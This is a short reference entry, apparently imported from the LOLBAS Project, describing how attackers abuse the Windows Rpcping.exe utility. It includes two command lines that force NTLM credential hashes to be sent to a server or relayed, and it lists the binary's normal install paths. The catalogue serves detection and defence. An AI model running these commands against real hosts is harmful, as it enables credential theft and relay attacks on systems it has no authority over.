---
title: "Rpcping.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, credentials]
---
# Rpcping.exe

Used to verify rpc connection

## How attackers use it
- **Credentials** (T1003): Send a RPC test connection to the target server (-s) and force the NTLM hash to be sent in the process.
  `rpcping -s 127.0.0.1 -e 1234 -a privacy -u NTLM`
- **Credentials** (T1187): Trigger an authenticated RPC call to the target server (/s) that could be relayed to a privileged resource (Sign not Set).
  `rpcping /s 10.0.0.35 /e 9997 /a connect /u NTLM`

## Normal locations
- `C:\Windows\System32\rpcping.exe`
- `C:\Windows\SysWOW64\rpcping.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
